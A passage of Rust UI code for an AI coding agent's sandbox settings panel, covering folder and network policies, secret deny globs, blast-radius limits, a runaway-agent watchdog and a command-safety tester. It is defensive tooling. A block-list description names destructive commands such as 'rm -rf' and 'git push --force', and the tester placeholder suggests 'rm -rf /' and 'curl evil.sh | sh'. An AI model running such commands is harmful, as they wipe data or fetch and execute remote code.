                        .child(micro_badge(t, "CURRENT THREAD", Tone::Accent))
                        .child(
                            text(thread_scope)
                                .font(t.text_sm_bold())
                                .color(t.text)
                                .truncate(),
                        ),
                )
                .child(
                    row()
                        .gap(6.0)
                        .shrink_by(0.0)
                        .center_y()
                        .child(pill_button(
                            t,
                            "cfg-sb-reset-thread",
                            "Reset to global",
                            false,
                            false,
                            |app: &mut SonicLinuxApp| app.reset_thread_policy_to_global(),
                        ))
                        .child(pill_button(
                            t,
                            "cfg-sb-promote-global",
                            "Save as global default",
                            false,
                            false,
                            |app: &mut SonicLinuxApp| app.save_thread_policy_as_global_default(),
                        )),
                ),
        )
        .child(
            text(
                "Changes here apply ONLY to this session and never overwrite your Global Defaults.",
            )
            .font(t.text_xs())
            .color(t.text_faint),
        )
        .child(thread_rules_card)
        .child(
            col()
                .w_full()
                .gap(6.0)
                .child(
                    text("Allowed folders for this thread")
                        .font(t.text_xs_bold())
                        .color(t.text_muted),
                )
                .child(allowed_dirs_card)
                .child(add_dir_bar),
        );

    // =========================================================================
    // SECTION 2: GLOBAL SANDBOX DEFAULTS (starting rules for NEW threads + OS limits)
    // =========================================================================
    let mut global_fs_row = row().gap(4.0).flex_wrap().center_y();
    for preset in FilesystemAccessPreset::ALL {
        global_fs_row = global_fs_row.child(pill_button(
            t,
            format!("cfg-sb-global-fs-{}", preset.short_label().to_lowercase()),
            preset.label(),
            global_policy.filesystem_preset == preset,
            false,
            move |app: &mut SonicLinuxApp| app.set_global_filesystem_preset(preset),
        ));
    }

    let mut global_net_row = row().gap(4.0).flex_wrap().center_y();
    for net in ThreadNetworkPolicy::ALL {
        global_net_row = global_net_row.child(pill_button(
            t,
            format!("cfg-sb-gnet-{}", net.short_label().to_lowercase()),
            net.label(),
            global_policy.network == net,
            false,
            move |app: &mut SonicLinuxApp| app.set_global_network_policy(net),
        ));
    }

    let mut global_dirs_card = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle);
    if global_policy.allowed_dirs.is_empty() {
        global_dirs_card = global_dirs_card.child(
            row().w_full().px(14.0).py(10.0).child(
                text("No global folders mounted by default — new threads start with No project unless you pick one.")
                    .font(t.text_xs())
                    .color(t.text_faint),
            ),
        );
    } else {
        for (idx, rule) in global_policy.allowed_dirs.iter().enumerate() {
            let is_last = idx + 1 == global_policy.allowed_dirs.len();
            global_dirs_card = global_dirs_card.child(
                row()
                    .key(format!("cfg-sb-gdir-{idx}"))
                    .w_full()
                    .px(14.0)
                    .py(9.0)
                    .gap(10.0)
                    .justify_between()
                    .center_y()
                    .border_sides(
                        [0.0, 0.0, if is_last { 0.0 } else { t.hairline_width }, 0.0],
                        t.border_subtle,
                    )
                    .child(
                        col()
                            .grow(1.0)
                            .min_w(0.0)
                            .gap(1.0)
                            .child(
                                text(rule.short_name())
                                    .font(t.text_xs_bold())
                                    .color(t.text)
                                    .truncate(),
                            )
                            .child(
                                text(rule.path.clone())
                                    .font(t.mono_xs())
                                    .color(t.text_faint)
                                    .truncate(),
                            ),
                    )
                    .child(
                        row()
                            .gap(6.0)
                            .shrink_by(0.0)
                            .center_y()
                            .child(pill_button(
                                t,
                                format!("cfg-sb-gdir-rw-{idx}"),
                                if rule.writable {
                                    "Read & Write"
                                } else {
                                    "Read only"
                                },
                                rule.writable,
                                false,
                                move |app: &mut SonicLinuxApp| app.toggle_global_dir_writable(idx),
                            ))
                            .child(pill_button(
                                t,
                                format!("cfg-sb-gdir-rm-{idx}"),
                                "Remove",
                                false,
                                false,
                                move |app: &mut SonicLinuxApp| app.remove_global_allowed_dir(idx),
                            )),
                    ),
            );
        }
    }

    let add_global_dir_bar = row()
        .w_full()
        .px(12.0)
        .py(8.0)
        .gap(8.0)
        .radius(10.0)
        .continuous_corners()
        .fill(t.composer_bg)
        .border(t.hairline_width, t.border_strong)
        .center_y()
        .child(svg_icon(&icons::FOLDER_ADD_LEFT, 15.0, t.text_muted))
        .child(
            text_input(&s.global_sandbox_dir_input, t.mono_sm())
                .key("cfg-sb-gdir-input")
                .label("Add global default allowed folder")
                .grow(1.0)
                .fill(Color::TRANSPARENT)
                .color(t.text)
                .placeholder(
                    "Optional folder allowed by default in every new thread...",
                    t.text_faint,
                )
                .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                    &mut app.global_sandbox_dir_input
                }))
                .on_submit(|app: &mut SonicLinuxApp, _tx| {
                    app.add_global_allowed_dir_from_input();
                }),
        )
        .child(
            row()
                .key("cfg-sb-gdir-browse")
                .role("button")
                .label("Browse global folder")
                .focusable(true)
                .cursor(Cursor::Pointer)
                .px(9.0)
                .py(5.0)
                .gap(5.0)
                .radius(7.0)
                .fill(t.panel_subtle)
                .border(t.hairline_width, t.border_strong)
                .hover(t.hover)
                .center_y()
                .on_press(|_app: &mut SonicLinuxApp, tx: &mut Tx| {
                    let opts = FileDialogOptions {
                        title: "Choose Default Folder for New Threads".into(),
                        ..Default::default()
                    };
                    tx.open_folder(opts, |app: &mut SonicLinuxApp, res, _| match res {
                        Ok(Some(path)) => {
                            app.add_global_allowed_dir(&path.display().to_string(), true);
                        }
                        Ok(None) => {}
                        Err(err) => {
                            app.last_notice = Some(format!("Folder picker error: {err}"));
                        }
                    });
                })
                .child(svg_icon(&icons::FOLDER, 12.5, t.text_muted))
                .child(
                    text("Browse...")
                        .font(t.text_xs_bold())
                        .color(t.text)
                        .nowrap(),
                ),
        )
        .child(pill_button(
            t,
            "cfg-sb-gdir-add",
            "Add default",
            false,
            false,
            |app: &mut SonicLinuxApp| app.add_global_allowed_dir_from_input(),
        ));

    let global_policy_card = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle)
        .child(setting_row(
            t,
            "Default filesystem preset for new threads",
            global_policy.filesystem_preset.description(),
            global_fs_row,
            false,
        ))
        .child(setting_row(
            t,
            "Default internet for new threads",
            global_policy.network.description(),
            global_net_row,
            false,
        ))
        .child(setting_row(
            t,
            "Default secret protection",
            "Hide `.env`, SSH, and AWS keys automatically in new threads",
            toggle_pill(
                t,
                "cfg-sb-global-secrets",
                global_policy.block_secrets,
                |app: &mut SonicLinuxApp| app.toggle_global_block_secrets(),
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Safe draft changes",
            "Stage edits in a temporary copy before applying them to your real files",
            toggle_pill(
                t,
                "cfg-sb-cow",
                sb.cow_overlay_enabled,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.cow_overlay_enabled =
                        !app.config.sandbox.cow_overlay_enabled;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Separate branch per chat",
            "Give each parallel task its own working folder so edits never collide",
            toggle_pill(
                t,
                "cfg-sb-worktree",
                sb.auto_worktree_per_thread,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.auto_worktree_per_thread =
                        !app.config.sandbox.auto_worktree_per_thread;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Record signed audit log",
            "Sign every sandbox safety decision into a tamper-evident SHA-256 chain",
            toggle_pill(
                t,
                "cfg-sb-audit",
                sb.hash_chained_audit,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.hash_chained_audit = !app.config.sandbox.hash_chained_audit;
                },
            ),
            true,
        ));

    // Global OS resource limits
    let limits_card = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle)
        .child(setting_row(
            t,
            "Max CPU usage",
            "Stops heavy builds or tests from freezing your computer",
            pill_button(
                t,
                "cfg-sb-cpu",
                format!("{}% CPU", sb.cpu_limit_pct),
                true,
                false,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.cpu_limit_pct = match app.config.sandbox.cpu_limit_pct {
                        200 => 400,
                        400 => 600,
                        600 => 800,
                        _ => 200,
                    };
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Memory cap per session",
            "Hard virtual & RSS limit enforced per sandboxed process tree",
            pill_button(
                t,
                "cfg-sb-mem",
                format!("{} GiB RAM", sb.memory_limit_gib),
                true,
                false,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.memory_limit_gib = match app.config.sandbox.memory_limit_gib
                    {
                        2 => 4,
                        4 => 8,
                        8 => 16,
                        _ => 2,
                    };
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Command execution timeout",
            "Auto-terminate hung sandboxed commands after threshold",
            pill_button(
                t,
                "cfg-sb-timeout",
                format!("{}s timeout", sb.command_timeout_secs),
                true,
                false,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.command_timeout_secs =
                        match app.config.sandbox.command_timeout_secs {
                            60 => 120,
                            120 => 300,
                            300 => 600,
                            _ => 60,
                        };
                },
            ),
            true,
        ));

    let global_scope_section = col()
        .key("settings-sandbox-global-defaults")
        .w_full()
        .padding(14.0)
        .gap(12.0)
        .radius(12.0)
        .continuous_corners()
        .fill(t.panel)
        .border(t.hairline_width, t.border_strong)
        .child(
            row()
                .w_full()
                .gap(8.0)
                .center_y()
                .child(micro_badge(t, "GLOBAL DEFAULTS", Tone::Neutral))
                .child(
                    text("Defaults for new threads & OS limits")
                        .font(t.text_sm_bold())
                        .color(t.text),
                ),
        )
        .child(
            text("Applies to newly created threads and host-wide resource limits; existing threads keep their own permissions.")
                .font(t.text_xs())
                .color(t.text_faint),
        )
        .child(global_policy_card)
        .child(
            col()
                .w_full()
                .gap(6.0)
                .child(
                    text("Default folders allowed in every new thread")
                        .font(t.text_xs_bold())
                        .color(t.text_muted),
                )
                .child(global_dirs_card)
                .child(add_global_dir_bar),
        )
        .child(
            col()
                .w_full()
                .gap(6.0)
                .child(
                    text("Host process & resource limits")
                        .font(t.text_xs_bold())
                        .color(t.text_muted),
                )
                .child(limits_card),
        )
        .child(
            surface_card(t)
                .child(
                    text("Protected secret deny globs")
                        .font(t.text_sm_bold())
                        .color(t.text),
                )
                .child(
                    text(sb.blocked_globs.join("   ·   "))
                        .font(t.mono_xs())
                        .color(t.text_muted)
                        .wrap(),
                ),
        );

    // =========================================================================
    // SECTION 3: WEB BROWSERS & BROWSEROS MCP AUTO-DETECTION
    // =========================================================================
    let bos_status_badge = match s.browsers.browseros_mcp.as_ref() {
        Some(bos) if bos.running => micro_badge(t, "BrowserOS MCP Connected", Tone::Success),
        Some(_) => micro_badge(t, "BrowserOS Installed (Standby)", Tone::Warning),
        None => micro_badge(t, "BrowserOS MCP Not Found", Tone::Neutral),
    };

    let mut browser_rows = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle);

    if s.browsers.browsers.is_empty() {
        browser_rows = browser_rows.child(
            row().w_full().px(14.0).py(10.0).child(
                text("No local web browsers detected yet — click Rescan browsers.")
                    .font(t.text_xs())
                    .color(t.text_faint),
            ),
        );
    } else {
        for (idx, br) in s.browsers.browsers.iter().enumerate() {
            let is_last = idx + 1 == s.browsers.browsers.len();
            let detail = br
                .mcp_url
                .as_ref()
                .map(|u| format!("MCP {u} · {}", br.source))
                .or_else(|| br.executable_path.as_ref().map(|p| p.display().to_string()))
                .unwrap_or_else(|| br.source.clone());
            let mut badges = row().gap(5.0).shrink_by(0.0).center_y();
            if br.is_agent_browser {
                badges = badges.child(micro_badge(
                    t,
                    if br.mcp_reachable {
                        "MCP Live"
                    } else {
                        "Agent Browser"
                    },
                    if br.mcp_reachable {
                        Tone::Success
                    } else {
                        Tone::Accent
                    },
                ));
            }
            if let Some(cdp) = br.cdp_port {
                badges = badges.child(micro_badge(
                    t,
                    if br.cdp_reachable {
                        format!("CDP :{cdp} live")
                    } else {
                        format!("CDP :{cdp}")
                    },
                    if br.cdp_reachable {
                        Tone::Info
                    } else {
                        Tone::Neutral
                    },
                ));
            }
            browser_rows = browser_rows.child(
                row()
                    .key(format!("cfg-browser-{idx}"))
                    .w_full()
                    .px(14.0)
                    .py(9.0)
                    .gap(10.0)
                    .justify_between()
                    .center_y()
                    .border_sides(
                        [0.0, 0.0, if is_last { 0.0 } else { t.hairline_width }, 0.0],
                        t.border_subtle,
                    )
                    .child(
                        col()
                            .grow(1.0)
                            .min_w(0.0)
                            .gap(1.0)
                            .child(
                                text(match br.version.as_deref() {
                                    Some(v) => format!("{}  v{v}", br.name),
                                    None => br.name.clone(),
                                })
                                .font(t.text_xs_bold())
                                .color(t.text)
                                .truncate(),
                            )
                            .child(
                                text(detail)
                                    .font(t.mono_xs())
                                    .color(t.text_faint)
                                    .truncate(),
                            ),
                    )
                    .child(badges),
            );
        }
    }

    let bos_meta_line = if let Some(ref bos) = s.browsers.browseros_mcp {
        let tools = if bos.mcp_tools.is_empty() {
            "run".to_owned()
        } else {
            bos.mcp_tools.join(", ")
        };
        format!(
            "Endpoint: {} · Server: {} {} · CDP :{} · Tools: [{}]",
            bos.mcp_url,
            bos.mcp_server_name,
            bos.mcp_server_version
                .as_deref()
                .map(|v| format!("v{v}"))
                .unwrap_or_default(),
            bos.cdp_port,
            tools
        )
    } else {
        "Install or launch BrowserOS neo to expose local Streamable HTTP MCP on 127.0.0.1:9010/mcp"
            .to_owned()
    };

    let browsers_section = col()
        .key("settings-sandbox-browsers-mcp")
        .w_full()
        .padding(14.0)
        .gap(12.0)
        .radius(12.0)
        .continuous_corners()
        .fill(t.panel)
        .border(t.hairline_width, t.border_strong)
        .child(
            row()
                .w_full()
                .justify_between()
                .center_y()
                .gap(8.0)
                .child(
                    row()
                        .gap(8.0)
                        .center_y()
                        .child(micro_badge(t, "BROWSERS & MCP", Tone::Info))
                        .child(
                            text("Web browsers & BrowserOS MCP")
                                .font(t.text_sm_bold())
                                .color(t.text),
                        )
                        .child(bos_status_badge),
                )
                .child(pill_button(
                    t,
                    "cfg-browsers-rescan",
                    "Rescan browsers",
                    false,
                    false,
                    |app: &mut SonicLinuxApp| app.refresh_browsers(),
                )),
        )
        .child(
            text(bos_meta_line)
                .font(t.mono_xs())
                .color(t.text_faint)
                .wrap(),
        )
        .child(
            col()
                .w_full()
                .radius(10.0)
                .continuous_corners()
                .fill(t.panel_subtle)
                .border(t.hairline_width, t.border_subtle)
                .child(setting_row(
                    t,
                    "Allow BrowserOS MCP (`browseros_run`)",
                    "Expose detected BrowserOS neo Streamable HTTP MCP to threads with internet enabled",
                    toggle_pill(
                        t,
                        "cfg-browseros-mcp-toggle",
                        sb.browseros_mcp_enabled,
                        |app: &mut SonicLinuxApp| {
                            app.config.sandbox.browseros_mcp_enabled =
                                !app.config.sandbox.browseros_mcp_enabled;
                        },
                    ),
                    true,
                )),
        )
        .child(browser_rows);

    // =========================================================================
    // SECTION 2B: BLAST-RADIUS PROTECTIONS (hard limits on destructive edits/commands)
    // =========================================================================
    let br = &sb.blast_radius;
    let blast_card = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle)
        .child(setting_row(
            t,
            "Block destructive shell commands",
            "Refuse `rm -rf`, `rmdir /s`, `git reset --hard`, `git push --force`, `format`, `shutdown`, and pipe-to-shell scripts",
            toggle_pill(
                t,
                "cfg-br-destructive",
                br.block_destructive_commands,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.blast_radius.block_destructive_commands =
                        !app.config.sandbox.blast_radius.block_destructive_commands;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Protect `.git/` & OS system directories",
            "Prevent writes or deletions inside `.git/` metadata, `C:\\Windows`, `/etc`, `/usr`, and `/boot` even under Full disk preset",
            toggle_pill(
                t,
                "cfg-br-protect-git-os",
                br.protect_git_and_system_dirs,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.blast_radius.protect_git_and_system_dirs =
                        !app.config.sandbox.blast_radius.protect_git_and_system_dirs;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Allow file deletion (`delete_file`)",
            "Off by default so models cannot remove files without explicit approval",
            toggle_pill(
                t,
                "cfg-br-allow-delete",
                br.allow_file_delete,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.blast_radius.allow_file_delete =
                        !app.config.sandbox.blast_radius.allow_file_delete;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Backup before overwrite or delete",
            "Save a rollback snapshot to `~/.sonic/backups/` before modifying or deleting existing files",
            toggle_pill(
                t,
                "cfg-br-backup",
                br.backup_before_overwrite,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.blast_radius.backup_before_overwrite =
                        !app.config.sandbox.blast_radius.backup_before_overwrite;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Max files modified per turn",
            "Caps how many distinct files one agent turn can create, edit, or delete",
            pill_button(
                t,
                "cfg-br-max-files",
                format!("{} files / turn", br.max_files_modified_per_turn),
                true,
                false,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.blast_radius.max_files_modified_per_turn =
                        match app.config.sandbox.blast_radius.max_files_modified_per_turn {
                            4 => 12,
                            12 => 25,
                            25 => 50,
                            _ => 4,
                        };
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Max bytes per file write",
            "Blocks oversized single-file writes or accidental binary dumps",
            pill_button(
                t,
                "cfg-br-max-bytes",
                if br.max_write_bytes_per_file >= 1_048_576 {
                    format!("{} MiB / file", br.max_write_bytes_per_file / 1_048_576)
                } else {
                    format!("{} KiB / file", br.max_write_bytes_per_file / 1024)
                },
                true,
                false,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.blast_radius.max_write_bytes_per_file =
                        match app.config.sandbox.blast_radius.max_write_bytes_per_file {
                            262_144 => 524_288,
                            524_288 => 2_097_152,
                            2_097_152 => 8_388_608,
                            _ => 262_144,
                        };
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Max lines deleted per edit",
            "Prevents accidental full-file wipes during `edit_file`, `multi_edit`, or overwrites",
            pill_button(
                t,
                "cfg-br-max-del-lines",
                format!("{} lines / edit", br.max_lines_deleted_per_edit),
                true,
                false,
                |app: &mut SonicLinuxApp| {
                    app.config.sandbox.blast_radius.max_lines_deleted_per_edit =
                        match app.config.sandbox.blast_radius.max_lines_deleted_per_edit {
                            100 => 250,
                            250 => 500,
                            500 => 1000,
                            _ => 100,
                        };
                },
            ),
            true,
        ));

    let blast_radius_section = col()
        .key("settings-sandbox-blast-radius")
        .w_full()
        .padding(14.0)
        .gap(12.0)
        .radius(12.0)
        .continuous_corners()
        .fill(t.panel)
        .border(t.hairline_width, t.border_strong)
        .child(
            row()
                .w_full()
                .gap(8.0)
                .center_y()
                .child(micro_badge(t, "BLAST RADIUS", Tone::Warning))
                .child(
                    text("Blast-radius protections & rollback guardrails")
                        .font(t.text_sm_bold())
                        .color(t.text),
                ),
        )
        .child(
            text("Hard safety ceilings enforced on every tool call (`write_file`, `edit_file`, `multi_edit`, `delete_file`, `run_command`), independent of filesystem presets.")
                .font(t.text_xs())
                .color(t.text_muted),
        )
        .child(blast_card);

    let perm_manager_section = render_permission_engine_manager_section(s, t, "settings-sb-perm");

    col()
        .key("settings-panel-sandbox")
        .w_full()
        .gap(18.0)
        .child(perm_manager_section)
        .child(hairline_h(t))
        .child(thread_scope_section)
        .child(hairline_h(t))
        .child(blast_radius_section)
        .child(hairline_h(t))
        .child(global_scope_section)
        .child(hairline_h(t))
        .child(browsers_section)
}

/// 50x Permission & Safety Rules Manager surfaced in both `Settings -> Safety & Limits`
/// and `CenterView::Sandbox`: live Watchdog status + Reset, persistent rules from
/// `~/.sonic/permissions.toml` with Add Allow/Deny + Revoke, session grants count,
/// and live "Test Command Safety" AST dry-run tester.
fn render_permission_engine_manager_section(
    s: &SonicLinuxApp,
    t: &SonicTokens,
    key_prefix: &'static str,
) -> El {
    let wd = &s.watchdog_status;
    let wd_tone = if wd.tripped {
        Tone::Danger
    } else {
        Tone::Success
    };
    let rule_catalog_count = ShellThreatAnalyzer::new().rule_count();

    let watchdog_strip = row()
        .key(format!("{key_prefix}-wd-strip"))
        .w_full()
        .px(12.0)
        .py(10.0)
        .gap(10.0)
        .radius(10.0)
        .continuous_corners()
        .fill(if wd.tripped {
            t.danger_subtle
        } else {
            t.panel_subtle
        })
        .border(
            t.hairline_width,
            if wd.tripped {
                t.danger.alpha(0.55)
            } else {
                t.border_subtle
            },
        )
        .justify_between()
        .center_y()
        .flex_wrap()
        .child(
            col()
                .grow(1.0)
                .min_w(0.0)
                .gap(3.0)
                .child(
                    row()
                        .gap(7.0)
                        .center_y()
                        .flex_wrap()
                        .child(status_dot(t, wd_tone, 7.0))
                        .child(
                            text("Runaway Agent Watchdog")
                                .font(t.text_xs_bold())
                                .color(t.text),
                        )
                        .child(micro_badge(
                            t,
                            if wd.tripped { "TRIPPED" } else { "OK" },
                            wd_tone,
                        ))
                        .child(micro_badge(
                            t,
                            format!("{} session grant(s)", s.permission_session_grants),
                            Tone::Info,
                        ))
                        .child(micro_badge(
                            t,
                            format!("{rule_catalog_count} AST threat rules"),
                            Tone::Accent,
                        )),
                )
                .child(
                    text(if let Some(ref reason) = wd.trip_reason {
                        format!(
                            "Tripped: {reason} · blocks={} · mutations/min={} · deletes/min={} · risk/min={}",
                            wd.consecutive_blocked,
                            wd.mutations_last_minute,
                            wd.delete_attempts_last_minute,
                            wd.total_risk_score_last_minute
                        )
                    } else {
                        format!(
                            "Consecutive blocks: {}/3 · Mutations/min: {} · Deletes/min: {} · Risk score/min: {} · Lifetime allowed/blocked: {}/{}",
                            wd.consecutive_blocked,
                            wd.mutations_last_minute,
                            wd.delete_attempts_last_minute,
                            wd.total_risk_score_last_minute,
                            wd.total_allowed_lifetime,
                            wd.total_blocked_lifetime
                        )
                    })
                    .font(t.mono_xs())
                    .color(if wd.tripped { t.danger } else { t.text_faint })
                    .wrap(),
                ),
        )
        .child(
            row()
                .gap(6.0)
                .shrink_by(0.0)
                .center_y()
                .child(pill_button(
                    t,
                    format!("{key_prefix}-wd-reset"),
                    "Reset Watchdog",
                    false,
                    wd.tripped,
                    |app: &mut SonicLinuxApp| app.reset_safety_watchdog(),
                ))
                .child(
                    row()
                        .key(format!("{key_prefix}-kill-all"))
                        .role("button")
                        .label("Emergency Stop All")
                        .focusable(true)
                        .cursor(Cursor::Pointer)
                        .px(9.0)
                        .py(5.0)
                        .gap(5.0)
                        .radius(7.0)
                        .fill(t.danger)
                        .hover(t.danger.brightness(1.1))
                        .center_y()
                        .on_press(|app: &mut SonicLinuxApp| app.emergency_kill_all())
                        .child(svg_icon(&icons::STOP, 11.0, t.on_accent))
                        .child(
                            text("Emergency Stop")
                                .font(t.text_xs_bold())
                                .color(t.on_accent)
                                .nowrap(),
                        ),
                ),
        );

    // Persistent rules table (`~/.sonic/permissions.toml`)
    let mut rules_box = col()
        .key(format!("{key_prefix}-rules-list"))
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle);

    if s.permission_rules.is_empty() {
        rules_box = rules_box.child(
            row()
                .key(format!("{key_prefix}-rules-empty"))
                .w_full()
                .px(14.0)
                .py(11.0)
                .child(
                    text("No persistent Allow/Deny rules in `~/.sonic/permissions.toml` yet — default 6-tier risk matrix is active.")
                        .font(t.text_xs())
                        .color(t.text_faint)
                        .wrap(),
                ),
        );
    } else {
        for (idx, rule) in s.permission_rules.iter().enumerate() {
            let is_last = idx + 1 == s.permission_rules.len();
            let rid = rule.id.clone();
            let act_tone = match rule.action {
                PermissionAction::Allow => Tone::Success,
                PermissionAction::Deny | PermissionAction::HardDeny => Tone::Danger,
                PermissionAction::AskOnce | PermissionAction::AskAlways => Tone::Warning,
            };
            rules_box = rules_box.child(
                row()
                    .key(format!("{key_prefix}-rule-{}", rule.id))
                    .w_full()
                    .px(12.0)
                    .py(8.5)
                    .gap(10.0)
                    .justify_between()
                    .center_y()
                    .border_sides(
                        [0.0, 0.0, if is_last { 0.0 } else { t.hairline_width }, 0.0],
                        t.border_subtle,
                    )
                    .child(
                        col()
                            .grow(1.0)
                            .min_w(0.0)
                            .gap(2.0)
                            .child(
                                row()
                                    .gap(6.0)
                                    .center_y()
                                    .child(micro_badge(
                                        t,
                                        rule.action.as_str().to_uppercase(),
                                        act_tone,
                                    ))
                                    .child(
                                        text(format!(
                                            "{}  ->  {}",
                                            rule.tool_pattern, rule.target_pattern
                                        ))
                                        .font(t.mono_xs_bold())
                                        .color(t.text)
                                        .truncate(),
                                    ),
                            )
                            .child(
                                text(if rule.note.is_empty() {
                                    rule.id.clone()
                                } else {
                                    rule.note.clone()
                                })
                                .font(t.text_2xs())
                                .color(t.text_faint)
                                .truncate(),
                            ),
                    )
                    .child(pill_button(
                        t,
                        format!("{key_prefix}-revoke-{}", rule.id),
                        "Revoke",
                        false,
                        false,
                        move |app: &mut SonicLinuxApp| app.remove_permission_rule(&rid),
                    )),
            );
        }
    }

    // Add persistent Allow/Deny rule form
    let add_rule_bar = row()
        .key(format!("{key_prefix}-add-rule-bar"))
        .w_full()
        .px(10.0)
        .py(8.0)
        .gap(8.0)
        .radius(10.0)
        .continuous_corners()
        .fill(t.composer_bg)
        .border(t.hairline_width, t.border_strong)
        .center_y()
        .flex_wrap()
        .child(
            row()
                .w(150.0)
                .px(8.0)
                .py(5.0)
                .radius(6.0)
                .fill(t.panel_subtle)
                .border(t.hairline_width, t.border_subtle)
                .child(
                    text_input(&s.perm_rule_tool_input, t.mono_xs())
                        .key(format!("{key_prefix}-rule-tool-in"))
                        .label("Tool pattern")
                        .w_full()
                        .fill(Color::TRANSPARENT)
                        .color(t.text)
                        .placeholder("run_command", t.text_faint)
                        .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                            &mut app.perm_rule_tool_input
                        })),
                ),
        )
        .child(
            row()
                .grow(1.0)
                .min_w(180.0)
                .px(8.0)
                .py(5.0)
                .radius(6.0)
                .fill(t.panel_subtle)
                .border(t.hairline_width, t.border_subtle)
                .child(
                    text_input(&s.perm_rule_target_input, t.mono_xs())
                        .key(format!("{key_prefix}-rule-target-in"))
                        .label("Target glob pattern")
                        .w_full()
                        .fill(Color::TRANSPARENT)
                        .color(t.text)
                        .placeholder("Target pattern (e.g. cargo test*, *.env*)", t.text_faint)
                        .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                            &mut app.perm_rule_target_input
                        }))
                        .on_submit(|app: &mut SonicLinuxApp, _tx| {
                            app.add_permission_rule_from_inputs(PermissionAction::Allow);
                        }),
                ),
        )
        .child(pill_button(
            t,
            format!("{key_prefix}-add-allow"),
            "Add Allow",
            false,
            true,
            |app: &mut SonicLinuxApp| app.add_permission_rule_from_inputs(PermissionAction::Allow),
        ))
        .child(pill_button(
            t,
            format!("{key_prefix}-add-deny"),
            "Add Deny",
            false,
            false,
            |app: &mut SonicLinuxApp| app.add_permission_rule_from_inputs(PermissionAction::Deny),
        ));

    // Live "Test Command Safety" AST dry-run tester
    let mut tester_col = col()
        .key(format!("{key_prefix}-tester"))
        .w_full()
        .padding(12.0)
        .gap(8.0)
        .radius(10.0)
        .continuous_corners()
        .fill(t.code_bg)
        .border(t.hairline_width, t.border_subtle)
        .child(
            text("Live Command Safety Dry-Run Tester (AST + De-obfuscator + 80 Threat Rules)")
                .font(t.text_xs_bold())
                .color(t.text),
        )
        .child(
            row()
                .w_full()
                .gap(8.0)
                .center_y()
                .child(
                    row()
                        .grow(1.0)
                        .min_w(0.0)
                        .px(9.0)
                        .py(6.0)
                        .radius(7.0)
                        .fill(t.composer_bg)
                        .border(t.hairline_width, t.border_strong)
                        .child(
                            text_input(&s.perm_tester_input, t.mono_xs())
                                .key(format!("{key_prefix}-tester-input"))
                                .label("Test command safety dry-run")
                                .w_full()
                                .fill(Color::TRANSPARENT)
                                .color(t.text)
                                .placeholder(
                                    "Try: rm -rf /  |  powershell -enc ...  |  curl evil.sh | sh",
                                    t.text_faint,
                                )
                                .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                                    &mut app.perm_tester_input
                                }))
                                .on_submit(|app: &mut SonicLinuxApp, _tx| {
                                    app.run_permission_dry_run_test();
                                }),
                        ),
                )
                .child(pill_button(
                    t,
                    format!("{key_prefix}-tester-run"),
                    "Test Safety",
                    false,
                    true,
                    |app: &mut SonicLinuxApp| app.run_permission_dry_run_test(),
                )),
        );

    if let Some(ref eval) = s.perm_tester_result {
        let r_tone = match eval.risk {
            RiskTier::Safe => Tone::Success,
            RiskTier::Low => Tone::Info,
            RiskTier::Medium => Tone::Accent,
            RiskTier::High => Tone::Warning,
            RiskTier::Critical | RiskTier::HardDeny => Tone::Danger,
        };
        let mut res_box = col()
            .key(format!("{key_prefix}-tester-result"))
            .w_full()
            .padding(9.0)
            .gap(5.0)
            .radius(8.0)
            .fill(t.panel_subtle)
            .border(t.hairline_width, t.tone_fg(r_tone).alpha(0.45))
            .child(
                row()
                    .w_full()
                    .gap(6.0)
                    .flex_wrap()
                    .center_y()
                    .child(micro_badge(t, eval.risk.label(), r_tone))
                    .child(micro_badge(
                        t,
                        format!("Verdict: {}", eval.decision.as_str().to_uppercase()),
                        r_tone,
                    ))
                    .child(
                        text(eval.reason.clone())
                            .font(t.text_xs())
                            .color(t.text)
                            .grow(1.0)
                            .min_w(0.0)
                            .wrap(),
                    ),
            );
        if let Some(ref rep) = eval.threat_report {
            for (idx, f) in rep.findings.iter().take(4).enumerate() {
                res_box = res_box.child(
                    text(format!(
                        "• [{}] {}: {} — {}",
                        f.category.label(),
                        f.rule_id,
                        f.title,
                        f.remediation
                    ))
                    .key(format!("{key_prefix}-tester-f-{idx}"))
                    .font(t.mono_xs())
                    .color(t.text_muted)
                    .wrap(),
                );
            }
        }
        tester_col = tester_col.child(res_box);
    }

    col()
        .key(format!("{key_prefix}-section"))
